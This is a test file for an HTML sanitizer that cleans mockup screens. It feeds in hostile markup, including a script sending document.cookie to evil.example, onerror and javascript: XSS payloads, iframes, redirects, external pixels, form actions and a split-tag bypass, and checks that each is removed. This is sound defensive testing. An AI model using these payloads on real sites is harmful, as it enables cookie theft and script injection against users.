import { MAX_SCREEN_BYTES, MAX_SCREENS, safeMockup, safeScreens } from './mockup-html.js';

describe('safeMockup', () => {
  it('keeps plain markup and inline CSS', () => {
    const html = '<!doctype html><html><head><style>body{background:#fff;color:#111}</style></head><body><h1>Check-in</h1><p dir="rtl">مرحبا</p></body></html>';
    expect(safeMockup(html)).toBe(html);
  });

  it.each([
    ['a script', '<h1>Check-in</h1><script>fetch("https://evil.example/?"+document.cookie)</script>', 'script'],
    ['an event handler', '<h1 onclick="steal()">Check-in</h1><img src=x onerror=alert(1)>', 'onclick'],
    ['a javascript: link', '<a href="javascript:alert(1)">Go to check-in</a>', 'javascript'],
    ['an embedded page', '<p>Check-in</p><iframe src="https://evil.example"></iframe><object data="x"></object><embed src="x">', 'iframe'],
    ['a meta refresh', '<meta http-equiv="refresh" content="0;url=https://evil.example"><p>hi there</p>', 'refresh'],
    ['an external image', '<p>hi there</p><img src="https://evil.example/pixel.png">', 'evil.example'],
    ['an external stylesheet', '<link rel="stylesheet" href="https://evil.example/a.css"><p>hi there</p>', 'evil.example'],
    ['a CSS import and external url()', '<style>@import url(https://evil.example/a.css); p{background:url(https://evil.example/x.png)}</style><p>hi there</p>', 'evil.example'],
    ['a form that would submit', '<form action="https://evil.example"><input name="a"><button>Send</button></form><p>hi there</p>', 'evil.example'],
    ['an html data: url', '<a href="data:text/html,<script>alert(1)</script>">x</a><p>hi there</p>', 'text/html'],
  ])('removes %s', (_name, html, needle) => {
    const out = safeMockup(html)!;
    expect(out.toLowerCase()).not.toContain(needle);
    expect(out).toMatch(/<\w/);
  });

  it('keeps the form controls a mockup needs (inputs, buttons, selects, textareas) but nothing that could submit or load', () => {
    const out = safeMockup('<form action="https://evil.example/x" method="post"><label>Name</label><input class="input" value="Khaled" formaction="https://evil.example/y"><select class="select"><option>One</option></select><textarea class="textarea">note</textarea><button class="btn" formaction="https://evil.example/z" autofocus>Save</button><input type="image" src="https://evil.example/i.png"></form>')!;
    for (const kept of ['<input class="input"', '<select class="select"', '<textarea class="textarea"', '<button class="btn"', 'Khaled']) expect(out).toContain(kept);
    for (const gone of ['<form', 'action', 'evil.example', 'autofocus']) expect(out).not.toContain(gone);
  });

  it('cannot be rebuilt from the pieces around a removed tag', () => {
    const out = safeMockup('<scr<script></script>ipt>alert(1)</scr<script></script>ipt><p>hi there</p>')!;
    expect(out.toLowerCase()).not.toContain('<script');
  });

  it('keeps inline data:image pictures and returns nothing for an empty or text-only answer', () => {
    expect(safeMockup('<p>hi there</p><div style="background:url(data:image/png;base64,AAAA)"></div>')).toContain('data:image/png;base64,AAAA');
    expect(safeMockup('   ')).toBeUndefined();
    expect(safeMockup('just words, no markup')).toBeUndefined();
    expect(safeMockup('<script>alert(1)</script>')).toBeUndefined();
  });

  it('bounds the size', () => {
    expect(safeMockup(`<p>${'a'.repeat(MAX_SCREEN_BYTES * 3)}</p>`)!.length).toBeLessThanOrEqual(MAX_SCREEN_BYTES);
  });
});

describe('safeScreens', () => {
  it('limits the count, cleans names and drops empty screens', () => {
    const screens = Array.from({ length: 9 }, (_, i) => ({ name: i === 0 ? '  Check-in <b>' : `Screen ${i}`, html: i === 1 ? '<script>x</script>' : `<p>screen ${i}</p>` }));
    const out = safeScreens(screens);
    expect(out.length).toBeLessThanOrEqual(MAX_SCREENS);
    expect(out[0]!.name).toBe('Check-in b');
    expect(out.map((s) => s.name)).not.toContain('Screen 1');
  });
});
